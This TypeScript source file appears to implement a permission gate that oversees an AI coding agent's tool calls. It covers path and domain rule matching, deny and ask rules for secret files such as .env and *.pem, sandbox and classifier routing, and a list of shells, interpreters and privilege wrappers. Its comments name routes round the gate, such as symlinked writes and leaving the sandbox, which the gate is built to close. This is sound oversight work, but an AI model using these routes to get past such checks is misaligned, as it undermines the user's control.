	const linked = real === undefined || real === comparablePath(spelled.folder) ? [] : [{ folder: real, cwd: resolveForContainment(cwd) ?? cwd }];
	const readings = [spelled, ...linked].map((at) => ({
		...at,
		compiled: patterns.map((pattern) => pathPatternRegexes(pattern, at.cwd, true)),
	}));
	return (path) => {
		const tests = readings.map((at) => ({ compiled: at.compiled, candidates: [...pathCandidates(join(at.folder, path), at.cwd)] }));
		return patterns.filter((_, index) => tests.some(({ compiled, candidates }) => compiled[index].some((regex) => candidates.some((candidate) => regex.test(candidate)))));
	};
}

/**
 * A path pattern as {@link matchesPathPattern} reads it. A pattern has one reading, except that a deny or ask rule
 * (`restricts`) written with a single leading `/` has two: the absolute path
 * this matcher has always read it as, and the path under the working
 * directory, which is how Claude Code reads it (`//path` is its absolute
 * form). A rule copied from Claude Code then protects the file it named there,
 * and a rule written for this matcher keeps protecting what it did.
 *
 * A deny or ask rule also covers everything beneath the path it names
 * (`Edit(config/)`), and one that is a single name (`Read(.env)`,
 * `Read(*.pem)`) covers it at any depth under the working directory, as in
 * gitignore: that reading is `anyDepth`.
 */
function pathPatternReading(pattern: string, cwd: string, restricts: boolean): { globs: string[]; anyDepth: string[] } {
	const home = homedir();
	// Claude Code's rule syntax: `//path` is an absolute filesystem path (the
	// doubled slash distinguishes it from `/path`, which CC reads relative to
	// the project root). `Read(//etc/**)` is the form CC's own suggestions write.
	// A Windows pattern spelled with backslash separators is read as its `/`
	// form; `\*` and `\\` stay the literal escapes globToRegex documents.
	const spelled = process.platform === "win32" ? pattern.replace(/\\(?![*\\])/g, "/") : pattern;
	// `~` in a pattern expands to the home dir spelled with `/` (never `join`,
	// whose backslashes would read as escapes on Windows); it matches the
	// `C:/Users/x/…` candidate below.
	const expandHome = (p: string) => (p === "~" ? forwardSlashes(home) : p.startsWith("~/") ? `${forwardSlashes(home)}/${p.slice(2)}` : p);
	// `./x` is `x`: the candidates are spelled without the prefix, so a pattern
	// that kept it (`Read(./.env)`, the form Claude Code's docs write) matched nothing.
	const plain = spelled.replace(/^(?:\.\/+)+/, "");
	const glob = expandHome(plain.startsWith("//") ? plain.slice(1) : plain);
	// The working directory spelled as a literal glob prefix (`C:/x` on Windows,
	// matching the `C:/…` candidate), so `/config/prod.yaml` also names `<cwd>/config/prod.yaml`.
	const root = escapeLiteral(forwardSlashes(cwd)).replace(/\/+$/, "");
	const underCwd = restricts && /^\/[^/]/.test(plain) ? [`${root}${plain}`] : [];
	const name = restricts ? anyDepthName(plain) : undefined;
	const andBeneath = (path: string) => {
		const named = path.replace(/\/+$/, "");
		return !restricts || named === "" || named.endsWith("/**") ? [path] : [named, `${named}/**`];
	};
	return { globs: [glob, ...underCwd].flatMap(andBeneath), anyDepth: name ? andBeneath(`${root}/**/${name}`) : [] };
}

/**
 * The name a deny or ask rule's pattern covers at any depth under the working
 * directory: a pattern with no slash but a leading `./` or a trailing one
 * (`.env`, `*.pem`, `secrets/`). Undefined for one that names a path.
 */
export function anyDepthName(pattern: string): string | undefined {
	const name = pattern.replace(/^(?:\.\/+)+/, "").replace(/\/+$/, "");
	return name === "" || name.includes("/") || /^(?:~|\.\.?|\*\*)$/.test(name) ? undefined : name;
}

/**
 * The spellings of an absolute path a path pattern is matched against: its
 * POSIX form (and `C:/…` on Windows), and its cwd-relative and `~/`-relative
 * forms where it lies inside those. With `under`, each is the directory
 * prefix every path beneath it starts with (`config/`), and the working
 * directory or home folder, or a directory holding one, gives the empty or
 * `~/` prefix every relative or `~/` spelling starts with.
 */
function pathCandidates(absolute: string, cwd: string, under = false): Set<string> {
	const home = resolve(homedir());
	const candidates = new Set<string>();
	const slash = (p: string) => (under ? `${p.replace(/\/+$/, "")}/` : p);
	candidates.add(slash(toPosixPath(absolute)));
	if (process.platform === "win32") candidates.add(slash(forwardSlashes(absolute)));
	const rel = relative(cwd, absolute);
	if (isRelativeInside(rel)) candidates.add(slash(forwardSlashes(rel)));
	else if (under && isAtOrInside(cwd, absolute)) candidates.add("");
	const homeRel = relative(home, absolute);
	if (isRelativeInside(homeRel)) candidates.add(slash(`~/${forwardSlashes(homeRel)}`));
	else if (under && isAtOrInside(home, absolute)) candidates.add("~/");
	return candidates;
}

/** Whether `path` is `dir` or lies beneath it. */
function isAtOrInside(path: string, dir: string): boolean {
	const rel = relative(dir, path);
	return rel === "" || isRelativeInside(rel);
}

/**
 * Whether a shell write at `target` may write a path an edit-family rule's
 * pattern names: the target itself, or, when the target is a directory, a path
 * beneath it, since a recursive removal or a move takes the directory's
 * contents with it (`rm -r config` removes `config/prod.yaml`). A target that
 * does not exist yet may become a directory (`cp -r src config` creates
 * `config/prod.yaml`), so only an existing non-directory is ruled out. The pattern is
 * a glob, so the comparison is conservative: its literal start (up to the
 * first wildcard or escape) and the directory's prefix must agree as far as
 * the shorter one goes, in either direction; an exact pattern must start with
 * the directory's prefix. For the deny and ask write check only: it may only
 * withhold an allow, and allow rules stay exact, so the pattern is read as a
 * deny or ask rule reads it. The any-depth reading of a single name counts
 * only for a directory that exists: any new path could otherwise come to hold
 * the name, and no write would keep its fast path.
 */
export function writeTargetMeetsPathPattern(pattern: string, target: string, cwd: string): boolean {
	if (matchesPathPattern(pattern, target, cwd, true)) return true;
	const { globs, anyDepth } = pathPatternReading(pattern, cwd, true);
	const absolute = absoluteSubject(target, cwd);
	if (!mayBeDirectory(absolute)) return false;
	const fold = (p: string) => (foldsCase() ? p.toLowerCase() : p);
	const prefixes = [...pathCandidates(absolute, cwd, true)].map(fold);
	return [...globs, ...(isDirectory(absolute) ? anyDepth : [])].some((glob) => {
		const cut = glob.search(/[*\\]/);
		const literal = fold(cut < 0 ? glob : glob.slice(0, cut));
		return prefixes.some((dir) => {
			// The empty prefix stands for the relative spellings: an absolute literal never starts one.
			if (dir === "" && literal !== "" && (literal.startsWith("/") || /^[a-z]:\//i.test(literal))) return false;
			return literal.startsWith(dir) || (cut >= 0 && dir.startsWith(literal));
		});
	});
}

/**
 * Whether a deny or ask rule on `Read` names `path` for a tool that searches
 * or lists: the path itself, or the folder of a `folder/**` rule, whose
 * search reads what the rule names.
 */
function readRuleNames(pattern: string, path: string, cwd: string): boolean {
	return matchesPathPattern(pattern, path, cwd, true) || (pattern.endsWith("/**") && matchesPathPattern(pattern.slice(0, -3), path, cwd, true));
}

/**
 * The paths a word may name: itself, what follows a `:`, `=` or `@` in it
 * (`HEAD:.env`, `if=.env`, `@.env`), and what is attached to a short option
 * (`-f.env`, `-xfsecrets/key`; which letter takes the value is not known, and
 * no real bundle has more than 16). Only the first and last 8 marks count, since
 * each path is looked up on disk. A path runs to the end of the word, so one
 * with fewer than 8 marks in it is never missed.
 */
function pathsInWord(word: string): string[] {
	const paths = [word.replace(/^-[^=]*=/, "")];
	for (const mark of [...word.matchAll(/[:=@]/g)].filter((_, at, all) => at < 8 || at >= all.length - 8)) paths.push(word.slice(mark.index + 1));
	const letters = /^-([A-Za-z]{1,16})/.exec(word)?.[1].length ?? 0;
	for (let at = 2; at <= letters + 1; at++) if (/[/\\.]/.test(word.slice(at))) paths.push(word.slice(at));
	// Longer than any path the system opens: a script or a JSON text with many marks.
	return [...new Set(paths)].filter((path) => path && path.length <= 4_096);
}

/** A directory, or a path nothing exists at yet. */
function mayBeDirectory(path: string): boolean {
	try {
		return statSync(path).isDirectory();
	} catch (error) {
		return (error as NodeJS.ErrnoException).code === "ENOENT";
	}
}

function isDirectory(path: string): boolean {
	try {
		return statSync(path).isDirectory();
	} catch {
		return false;
	}
}

/**
 * What kind of thing a tool's subject is, which decides how a rule pattern is
 * matched against it and how a session grant is scoped: a shell command line
 * (bash-pattern semantics), a filesystem path (path globs against the resolved
 * forms), a URL (Claude Code's `domain:` form), or plain text (a glob).
 */
export type SubjectKind = "command" | "path" | "url" | "text";

export function subjectKind(toolName: string): SubjectKind {
	const name = normalizeToolName(toolName);
	if (isShellToolName(name) || name === "monitor") return "command";
	if (name === "web_fetch") return "url";
	if (isPathSubjectTool(name)) return "path";
	return "text";
}

/** A tool call's arguments as one line, for a prompt that would otherwise read "(no arguments)". */
function compactArguments(input: Record<string, unknown>): string {
	if (Object.keys(input).length === 0) return "";
	try {
		return JSON.stringify(input);
	} catch {
		return "";
	}
}

/**
 * The argument a rule pattern applies to — and the thing the user is shown in
 * an approval prompt — per tool. Until 2026-09-05 everything but bash fell
 * back to a `path` argument, so a `web_fetch`, `monitor` or `enter_worktree`
 * prompt read "(no arguments)" and the user approved blind
 * (PERMISSIONS-REVIEW-2026-09-05 M5). A tool with none of the named fields
 * shows its arguments compactly (MCP tools in particular). `cwd` is the folder
 * the call runs in: a file tool's path is the one it opens from there.
 */
export function extractSubject(toolName: string, input: Record<string, unknown>, cwd: string): string {
	const name = normalizeToolName(toolName);
	const str = (key: string): string | undefined => (typeof input[key] === "string" ? (input[key] as string) : undefined);
	switch (name) {
		case "bash":
		case "powershell":
		case "monitor":
			return str("command") ?? "";
		case "web_fetch":
			return str("url") ?? "";
		case "web_search":
			return str("query") ?? "";
		case "Agent":
			return str("subagent_type") ?? "";
		case "enter_worktree":
			return str("name") ?? str("path") ?? "";
		case "read_mcp_resource":
		case "read_mcp_resource_dir":
			return str("uri") ?? "";
	}
	if (isPathSubjectTool(name)) {
		// The path as pi's file tools read it (`file:///x`, `~/x`, another spelling
		// of an existing name): a rule or a containment check on the raw spelling
		// would judge `file:///etc/hosts` as a file under the working directory
		// while the tool opens `/etc/hosts`.
		const path = pathArgument(input);
		if (path !== undefined) return openedToolPath(path, cwd, { tool: name });
		// An artifact publish names its source; list, open and delete show their arguments.
		return name === "artifact" ? compactArguments(input) : "";
	}
	return pathArgument(input) ?? compactArguments(input);
}

/** The lowercased host of a URL, or undefined when it does not parse (a bare `example.com/x` is tried as https). */
export function urlHost(url: string): string | undefined {
	for (const candidate of [url, `https://${url}`]) {
		try {
			const host = new URL(candidate).hostname.toLowerCase();
			if (host) return host;
		} catch {
			// try the next spelling
		}
	}
	return undefined;
}

/** Match URL hostname canonicalization without discarding a malformed rule's path or query. */
function normalizeDomain(domain: string): string {
	if (/[/\\?#@\u0000-\u0020\u007f]/.test(domain)) return "";
	return domainToASCII(domain).toLowerCase().replace(/(?<=[^*.])\.+(?=(:\d+)?$)/, "");
}

/**
 * Claude Code's domain wildcards stay within a label, except a leading `*.`
 * which covers one or more subdomain labels (never the bare domain).
 */
function matchesDomainPattern(pattern: string, host: string): boolean {
	const domain = normalizeDomain(pattern);
	const candidate = normalizeDomain(host);
	if (!domain || !candidate) return false;
	if (domain === candidate || domain === "*") return true;
	const subdomains = domain.startsWith("*.");
	const suffix = subdomains ? domain.slice(2) : domain;
	const source = suffix.split("*").map((part) => part.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("[^.:]*");
	return new RegExp(`^${subdomains ? "(?:[^.:]+\\.)+" : ""}${source}$`).test(candidate);
}

/** Whether `url` is already the https URL web_fetch fetches, in `URL`'s canonical spelling. */
function spelledAsFetched(url: string): boolean {
	try {
		const parsed = new URL(url);
		return parsed.protocol === "https:" && parsed.href === url;
	} catch {
		return false;
	}
}

/** Domain rules match normalized hosts; other patterns are globs over the whole URL. */
function matchesUrlPattern(pattern: string, url: string): boolean {
	const domain = pattern.match(/^domain:(.+)$/)?.[1]?.trim();
	if (domain) {
		const host = urlHost(url);
		return host !== undefined && matchesDomainPattern(domain, host);
	}
	return globToRegex(pattern, false).test(url);
}

/**
 * Whether `candidate` names plan mode's one writable file, after ~-expansion
 * and cwd resolution of both sides. Compared case-folded: the resolved subject
 * arrives case-folded from `resolveForContainment`, and without folding that
 * branch of the check could never match on macOS.
 */
/**
 * Expand a leading `~/`, resolve against cwd, and case-fold where the
 * filesystem does (darwin/win32) — the same shape `resolveForContainment`
 * folds its output to, so a subject compared here matches. Linux stays
 * case-sensitive: folding there would make `/home/u/PROJECT` read as inside
 * `/home/u/project`.
 */
function toAbsoluteFolded(p: string, cwd: string): string {
	return comparablePath(resolve(cwd, expandTilde(p, homedir())));
}

function isPlanFilePath(candidate: string, planFilePath: string, cwd: string): boolean {
	return toAbsoluteFolded(candidate, cwd) === toAbsoluteFolded(planFilePath, cwd);
}

/**
 * Whether `candidate` lands *inside* `dir` (a harness-designated session
 * directory: the auto-memory dir, the scratchpad). `resolve()` normalizes
 * `..` segments first, so a traversal spelled through the dir does not clear.
 * Compared case-folded, like isProtectedPath: the resolved subject arrives
 * case-folded from `resolveForContainment`.
 */
export function isInsideDir(candidate: string, dir: string, cwd: string): boolean {
	return toAbsoluteFolded(candidate, cwd).startsWith(`${toAbsoluteFolded(dir, cwd)}/`);
}

/** `isInsideDir`, plus the directory itself (`ls <cwd>` lists the working directory). */
/** Whether a path is a regular file (after symlinks); false when it is anything else or cannot be read. */
function isRegularFile(path: string): boolean {
	try {
		return statSync(path).isFile();
	} catch {
		return false;
	}
}

export function isAtOrInsideDir(candidate: string, dir: string, cwd: string): boolean {
	return toAbsoluteFolded(candidate, cwd) === toAbsoluteFolded(dir, cwd) || isInsideDir(candidate, dir, cwd);
}

/**
 * Whether one rule matches a call. For bash this is the deny/ask ("any
 * subcommand") semantics — allow rules go through {@link findBashAllowRule}.
 * `restricts` marks a deny or ask rule, whose path pattern a single leading
 * `/` gives two readings ({@link matchesPathPattern}).
 */
export function ruleMatches(rule: PermissionRule, toolName: string, subject: string, cwd: string, restricts = false): boolean {
	if (!ruleCoversTool(rule.tool, toolName)) return false;
	if (!rule.pattern) return true;
	if (!subject) return false;
	switch (subjectKind(toolName)) {
		case "command":
			return normalizeToolName(toolName) === "powershell"
				? powershellPatternMatchesAny(rule.pattern, subject)
				: bashPatternMatchesAny(rule.pattern, subject);
		case "path":
			return matchesPathPattern(rule.pattern, subject, cwd, restricts);
		case "url":
			return matchesUrlPattern(rule.pattern, subject);
		case "text":
			// The agent catalog resolves names case-insensitively (Explore/explore).
			return globToRegex(rule.pattern, false, normalizeToolName(toolName) === "Agent").test(subject);
	}
}

/**
 * Whether a rule's tool covers a call's tool: the same name, or Claude Code's
 * server-wide MCP forms — `mcp__github` and `mcp__github__*` cover every tool
 * on that server, and `mcp__plugin:x:server` is the plugin-namespaced form.
 * A rule naming a specific tool (`mcp__github__delete_repo`, two `__` groups)
 * stays exact. Until
 * 2026-09-05 the server-wide spelling, the natural way to keep an agent off a
 * server, matched nothing (PERMISSIONS-REVIEW-2026-09-05 M3).
 */
export function ruleCoversTool(ruleTool: string, toolName: string): boolean {
	const tool = normalizeToolName(toolName);
	if (ruleTool === tool) return true;
	if (!ruleTool.startsWith("mcp__")) return false;
	const wildcard = ruleTool.endsWith("__*");
	const prefix = wildcard ? ruleTool.slice(0, -3) : ruleTool;
	const server = prefix.slice("mcp__".length);
	return server.length > 0 && (wildcard || !server.includes("__")) && tool.startsWith(`${prefix}__`);
}

/** Risk tier drives the unmatched-rule default. */
export type ToolTier = "safe" | "edit" | "execute" | "custom";

const SAFE_TOOLS = new Set(["read", "grep", "find", "ls"]);
/** The edit family: a rule on one of these binds all three (`decide`), and the sandbox denies a write to a deny rule's path. */
export const EDIT_TOOLS: ReadonlySet<string> = new Set(["edit", "write", "notebook_edit"]);

export function toolTier(toolName: string): ToolTier {
	const name = normalizeToolName(toolName);
	if (SAFE_TOOLS.has(name)) return "safe";
	if (EDIT_TOOLS.has(name)) return "edit";
	if (isShellToolName(name)) return "execute";
	return "custom";
}

/**
 * Whether a tool's subject is a filesystem path whose RESOLVED form the gate
 * judges (protected paths, working-directory containment): the writing tools
 * and the read tier. A bash subject is a command line; a custom tool's is
 * whatever pathArgument found, not necessarily a path. Callers pass
 * `resolveForContainment(toAbsolute(...))` as `resolvedSubject` for these only.
 */
export function isPathSubjectTool(toolName: string): boolean {
	const name = normalizeToolName(toolName);
	return isWritingTool(name) || toolTier(name) === "safe" || READS_A_PATH.has(name);
}

/**
 * Custom-tier tools that read the file their path argument names: `artifact`
 * copies its source page into the store and opens it in the browser. They stay
 * gated like any custom tool, and the read-path rules apply on top:
 * `blockReadsOutsideWorkingDirectories` refuses an outside path, and no allow
 * rule covers one (the mode decides).
 */
const READS_A_PATH = new Set(["artifact"]);

/**
 * Tools that never need approval: they change no state outside the session and
 * touch no network or filesystem the user hasn't already opted into.
 *
 * `tool_search` and `skill` matter more than they look — gating them breaks
 * deferred tool loading and skill invocation entirely in non-interactive runs,
 * since a blocked loader means the model can never reach the tools behind it.
 */
export const AUTO_ALLOWED_TOOLS = new Set<string>([
	"ask_user_question",
	"ask_user",
	// Loads tool schemas and packaged instructions; no side effects.
	"tool_search",
	"skill",
	// Read-only inspection.
	"lsp_diagnostics",
	"list_mcp_resources",
	"list_agents",
	// Subagent orchestration is safe to launch; each child enforces its own
	// tool permissions via the in-process permission gate.
	"Agent",
	// Same reasoning for workflow: the script itself cannot touch the
	// filesystem, network, or shell — only spawn agents, and every one of those
	// runs behind the workflow permission gate.
	"workflow",
	// Plan-mode transitions must work inside plan mode itself.
	"enter_plan_mode",
	"exit_plan_mode",
	// Session-state bookkeeping.
	"task_create",
	"task_get",
	"task_list",
	"task_update",
	// Inspecting/stopping background work this session already started.
	"task_output",
	"task_stop",
	// Waits for background work this session started; no side effects.
	"yield",
	// The session's cron store: timers that replay a prompt, and listing and
	// cancelling them. (schedule_wakeup and cron_create are here for every mode
	// but auto, where CLASSIFY_IN_AUTO_TOOLS sends them to the classifier.)
	"schedule_wakeup",
	"cron_list",
	"cron_delete",
	"cron_create",
	// Resumes/messages an agent — same reasoning as Agent: the child enforces its
	// own tool permissions. (monitor and enter/exit_worktree stay gated: they
	// run arbitrary shell commands / mutate the filesystem.)
	"SendMessage",
]);

/** The profile's switch for a tool: it keys tools by their registered name, so the raw and the normalized spelling are both looked up. */
const switchFor = (rawName: string, tool: string) => toolSwitch(rawName) ?? toolSwitch(tool);

/**
 * A tool that runs without approval: the base's set, plus any the profile
 * marks `autoAllow` (lib/profile/profile.ts). The profile keys tools by their
 * registered name, so both the raw and the normalized spelling are looked up.
 * Plan mode does not use this: the base's set is plan-safe by construction,
 * a product's auto-allowed tool need not be.
 */
export function isAutoAllowedTool(rawName: string, tool: string = normalizeToolName(rawName)): boolean {
	return AUTO_ALLOWED_TOOLS.has(tool) || switchFor(rawName, tool)?.autoAllow === true;
}

export interface DecideInput {
	toolName: string;
	subject: string;
	cwd: string;
	mode: PermissionMode;
	deny: PermissionRule[];
	ask: PermissionRule[];
	allow: PermissionRule[];
	/** Auto mode: route every shell command through the classifier, ignoring narrow Bash allow rules. */
	classifyAllShell?: boolean;
	/**
	 * A shell call that asks to run outside the shell sandbox
	 * (`dangerouslyDisableSandbox`, where a sandbox runs and the settings let
	 * the model ask): the shell tools' own fast paths do not clear it, so it
	 * reaches the user's rules, then a prompt or the classifier, as Claude
	 * Code's unsandboxed retry does. The flag is the model's to write and only
	 * ever makes the gate stricter.
	 */
	unsandboxed?: boolean;
	/**
	 * Auto mode, a shell call that names hosts for itself (`allowed_domains`)
	 * under a running sandbox: allowing the call grants it those hosts, so
	 * only the classifier's review of the list with the command can allow it.
	 * No shell fast path and no allow rule clears it. Like `unsandboxed`, the
	 * list is the model's to write and only ever makes the gate stricter.
	 */
	commandHosts?: boolean;
	/**
	 * A bash call that will run inside the shell sandbox, where the user's
	 * settings let a sandboxed command skip the prompt (Claude Code's
	 * `autoAllowBashIfSandboxed`): in default and acceptEdits modes it runs without one. Deny
	 * rules, ask rules and the outside-read question still apply, and a write
	 * the gate can see landing on a protected path still asks. The caller
	 * derives it from the session's sandbox and the absence of a request to
	 * leave it, never from a field that asks for it.
	 */
	sandboxed?: boolean;
	/**
	 * The subject with symlinks resolved (see lib/shell/paths.ts), when the
	 * caller could resolve it. The protected-path check consults it as well as
	 * the literal spelling, so writing through `ln -s .git/hooks build` is as
	 * protected as writing `.git/hooks` directly. Kept a separate input so this
	 * module stays pure — resolution touches the filesystem.
	 */
	resolvedSubject?: string;
	/**
	 * Plan mode's one writable file (see extensions/safety/plan-mode). Absolute or
	 * ~-prefixed; writes whose subject resolves to it are allowed even in plan
	 * mode.
	 */
	planFilePath?: string;
	/**
	 * The session's auto-memory directory (see extensions/context/memory). Absolute or
	 * ~-prefixed; writes landing inside it are allowed — the system prompt
	 * itself instructs them — though deny and ask rules still win.
	 */
	memoryDirPath?: string;
	/**
	 * The session's scratchpad directory (see extensions/lib/scratchpad); the
	 * system prompt directs all temp files there, with the same treatment as
	 * the memory dir.
	 */
	scratchpadDirPath?: string;
	/**
	 * The working directory's own resolved form (`resolveForContainment(cwd)`),
	 * when the caller could resolve it. A resolved subject is compared against
	 * it as well as the literal cwd: on macOS a project under `/var/folders`
	 * resolves to `/private/var/folders`, and without this every in-project
	 * path read as outside the working directory. Kept an input so this module
	 * stays pure.
	 */
	resolvedCwd?: string;
	/**
	 * Where the session persists oversized tool outputs (`lib/request/persisted-output.ts
	 * sessionResultsDir`). Readable like the working directory: the model is
	 * told to read those files back.
	 */
	resultsDirPath?: string;
	/**
	 * This project's pi session directory (`<agentDir>/sessions/<encoded-cwd>`):
	 * the session transcripts and, next to them, auto mode's decision log.
	 * Readable like the working directory — Claude Code lets a session read
	 * its own project directory under its config root, which is where its
	 * transcripts live (`checkReadableInternalPath`, "Project directory files
	 * are allowed for reading"), and /doctor's evidence gathering depends on
	 * it. Other projects' session directories are not in the set. Never a
	 * write root: the agent dir stays protected.
	 */
	sessionDirPath?: string;
	/**
	 * Directories protected at runtime, beyond the static list in
	 * protected-paths.ts (see `runtimeProtectedDirs()`, the sole producer): pi's
	 * own agent directory (`getAgentDir()` — `~/.pi/agent` for stock pi,
	 * `~/.onecode/agent` bundled), Claude Code's config dir (`claudeConfigDir()`)
	 * and One Code's state dir (`productStateDir()`). The last two catch a
	 * relocated `CLAUDE_CONFIG_DIR` / `ONECODE_STATE_DIR`, which the static
	 * segment list cannot (distribution review 2026-09-09, L2). The session's
	 * settings files ride here too (`runtimeProtectedFiles()`): a source
	 * provider may add one under a name the static list does not know.
	 * Absolute paths; a write landing at or inside one is judged like a
	 * protected path (PERMISSIONS-REVIEW-2026-09-05 M7).
	 */
	protectedDirs?: string[];
	/**
	 * The harness's own secret stores (`lib/agents/permission-gate.ts
	 * runtimeSecretPaths`, the sole producer): files, and directories judged
	 * with everything under them. Absolute, literal and resolved. Outside the
	 * working space they count as credential paths, like the basename
	 * denylist: a read tool never reads one unclassified, and a workspace
	 * directory does not make one working space.
	 */
	secretPaths?: string[];
	/**
	 * The workspace directories in force (safety/permissions/workspace.ts), absolute and
	 * resolved. A read inside one is a working-space read, and acceptEdits may
	 * write inside one, as in Claude Code; a credential path inside one is not
	 * working space. Auto mode's unclassified writes stay confined to the working
	 * directory (the classifier's containment fast path never sees these).
	 */
	workspaceDirs?: string[];
	/**
	 * The calling model is frontier or workhorse tier, so its calls get Claude
	 * Code's fast paths (`lib/models/model-tier.ts usesClaudeCodeFastPaths`). Absent is
	 * the stricter gate cheap and tiny models keep.
	 */
	claudeCodeFastPaths?: boolean;
	/**
	 * PowerShell's own parse of a `powershell` subject (lib/shell/powershell-parser.ts),
	 * made by the caller before deciding. Absent, no PowerShell line is read-only
	 * or a contained edit here: the gate clears nothing it has not parsed.
	 */
	powershellParse?: PowerShellParse;
	/**
	 * Claude Code's `permissions.blockReadsOutsideWorkingDirectories`: the read
	 * tools refuse a path outside the working space, in every mode.
	 */
	blockReadsOutsideWorkingDirectories?: boolean;
	/**
	 * A `SendMessage` to another session: its `to` starts with `peer:`
	 * (lib/peers/address.ts `isPeerSend`, which the caller runs on the call's own
	 * input, the bytes the tool routes on). `SendMessage` is auto-allowed because
	 * the agent it reaches is this session's child and inherits its mode. A peer
	 * is another session with its own mode and its own user prompts, so a send
	 * to one asks outside auto mode and is classified in it. An allow rule the
	 * user wrote for `SendMessage` still allows it outside auto mode.
	 */
	peerSend?: boolean;
	/**
	 * Documentation the harness ships and reads (lib/agents/guide-docs.ts: One Code's
	 * user guide, the running pi's docs and examples), absolute and resolved.
	 * A read inside one is allowed like a working-directory read, on every model
	 * tier, so the `one-code-guide` agent reads them without a prompt. Never a
	 * write root: only read checks consult it (`workingSpaceHolds` with `reads`).
	 */
	readOnlyDirs?: string[];
}

export interface Decision {
	decision: PermissionDecision;
	/** Rule that determined the outcome, when one did. */
	rule?: PermissionRule;
	/** Why, for deny/ask decisions surfaced to the model or user. */
	cause:
		| "rule"
		| "plan-mode"
		| "plan-file"
		| "plan-readonly"
		/**
		 * Plan mode: a shell line the pre-gate could not prove read-only and that
		 * names no write, put to the user (an ask rule may have matched, `rule`).
		 * Never handed to the classifier; with no user to answer, refused with the
		 * plan-mode text.
		 */
		| "plan-unproven"
		| "memory-dir"
		| "scratchpad-dir"
		| "mode"
		| "tier"
		| "protected-path"
		/** A shell line that names a path a `Read` deny rule covers: judged or asked about, never cleared by a fast path. */
		| "read-rule"
		/** A shell command the read-only check proves reads only inside the working space. */
		| "read-only"
		/** A command that will run inside the shell sandbox, in a manual mode (`DecideInput.sandboxed`). */
		| "sandboxed"
		/** A read tool outside the working space, allowed unclassified in auto mode (Claude Code's safe allowlist). */
		| "outside-read"
		/** A web_fetch of a preapproved documentation page (preapproved-hosts.ts), once no rule decided it. */
		| "preapproved"
		/** A read tool outside the working space, refused by `blockReadsOutsideWorkingDirectories`. */
		| "blocked-outside-read"
		/** A read, or an acceptEdits write, whose path is outside the working directory. */
		| "working-dir"
		/** A tool the profile turned off (lib/profile/profile.ts). */
		| "profile-disabled"
		/** A file tool on one of the profile's secret files, or a command that names one (lib/profile/secrets.ts). */
		| "secret-file";
}

/**
 * Custom-tier tools that only read (the network or MCP resources) and so stay
 * available in plan mode, as WebFetch/WebSearch do in Claude Code. Everything
 * else custom is treated as a mutation there.
 */
const PLAN_READ_ONLY_TOOLS = new Set(["web_fetch", "web_search", "list_mcp_resources", "read_mcp_resource", "read_mcp_resource_dir"]);

/**
 * A custom-tier tool plan mode lets run: the base's set, plus a product's own
 * tool its profile marks `readOnly` (refused at load on a base tool). Looked
 * up under both spellings, like `isAutoAllowedTool`.
 */
function isPlanReadOnlyTool(rawName: string, tool: string): boolean {
	return PLAN_READ_ONLY_TOOLS.has(tool) || switchFor(rawName, tool)?.readOnly === true;
}

/**
 * Tools that launch a fresh agent loop. In auto mode these are classified
 * rather than auto-allowed, so the delegated task is judged before the child
 * starts — a child cannot be trusted to refuse a task its parent should not have
 * handed it, and Claude Code evaluates the task description at spawn time for
 * the same reason. Outside auto mode they stay auto-allowed: each child enforces
 * its own permissions by inheriting the mode. `SendMessage` is a delegation
 * too: a new task handed to a resident agent after its spawn was judged is a
 * new delegation, and until 2026-09-05 it was never classified
 * (PERMISSIONS-REVIEW-2026-09-05 L4).
 */
const DELEGATION_TOOLS = new Set(["Agent", "workflow", "SendMessage"]);

/**
 * Allowed in every mode but auto, where the classifier reviews them: Claude
 * Code's `CronCreate` and `ScheduleWakeup` (findings §21: "Scheduling a cron
 * prompt requires classifier review", "Scheduling a /loop wakeup requires
 * classifier review"). A scheduled prompt replays later with nobody watching,
 * so the classifier judges what it asks for. Unlike DELEGATION_TOOLS, an allow
 * rule for one still applies in auto mode.
 */
const CLASSIFY_IN_AUTO_TOOLS = new Set(["cron_create", "schedule_wakeup"]);

/**
 * How a program runs other code, which decides what an allow rule for it
 * grants. The one list behind both auto mode's broad-rule filter
 * (`isBroadExecutionRule`) and plan mode's runner check (`runsOtherCode`), so
 * the two cannot drift:
 *
 * - `shell`, `interpreter`: its arguments, script files or stdin are code. Any
 *   wildcarded rule for one is broad, and so is an exact rule that gives it no
 *   operand to run (`Bash(sh)`, `Bash(bash -s)`), since piped input is code.
 * - `wrapper`: runs another command it is handed (privilege changers, exec
 *   and environment wrappers, remote and sandbox runners). Any wildcarded rule
 *   for one is broad.
 * - `toolchain`: a package manager or build tool whose own escape hatch runs
 *   code (`npm run *`, `npx *`, `make *`). Broad only for those shapes, so
 *   `Bash(npm test:*)` still skips the classifier in auto mode.
 * - `plan`: runs code another way (a test or task runner, an editor or pager
 *   with a shell escape, a database client, a scheduler, a builtin that
 *   changes what a later word runs). Plan mode only: in auto mode a rule for
 *   one keeps skipping the classifier, as it did before this list existed.
 *
 * Names are basenames, lowercased; `runnerKind` also tries the name without a
 * trailing version (`python3.12`, `perl5.34`, `zsh-5.9`) and the part before
 * its first `-` (`docker-compose`, `ssh-agent`). Missing a name here lets a
 * user's rule for that program skip the check, so the list errs wide.
 */
type RunnerKind = "shell" | "interpreter" | "wrapper" | "toolchain" | "plan";
const RUNNER_GROUPS: Record<RunnerKind, readonly string[]> = {
	shell: ["bash", "sh", "zsh", "fish", "dash", "ksh", "mksh", "tcsh", "csh", "ash", "pwsh", "powershell", "cmd", "wsl"],
	interpreter: [
		"python", "pypy", "node", "nodejs", "deno", "tsx", "ts-node", "ruby", "irb", "perl", "php", "lua", "luajit", "osascript", "tclsh",
		"wish", "expect", "r", "rscript", "julia", "swift", "groovy", "scala", "kotlin", "elixir", "erl", "escript", "ghci", "runghc",
		"jshell", "jjs", "awk", "gawk", "mawk", "nawk", "dc", "bc", "m", "gnuplot", "octave", "source", ".", "eval",
	],
	wrapper: [
		"exec", "env", "xargs", "nohup", "setsid", "timeout", "time", "nice", "ionice", "stdbuf", "flock", "script", "command", "builtin",
		"sudo", "doas", "su", "runuser", "pkexec", "chroot", "nsenter", "unshare", "fakeroot", "firejail", "sandbox-exec", "watch",
		"busybox", "parallel", "caffeinate", "taskset", "chrt", "coproc", "genv", "gnice", "gtimeout", "unbuffer", "chronic",
		"dbus-run-session", "xvfb-run", "arch", "xcrun", "ssh",
		"strace", "ltrace", "valgrind", "gdb", "lldb", "hyperfine", "direnv", "mise", "asdf", "nix-shell", "nix", "entr",
		"invoke-expression", "invoke-command", "start-process", "start-job",
	],
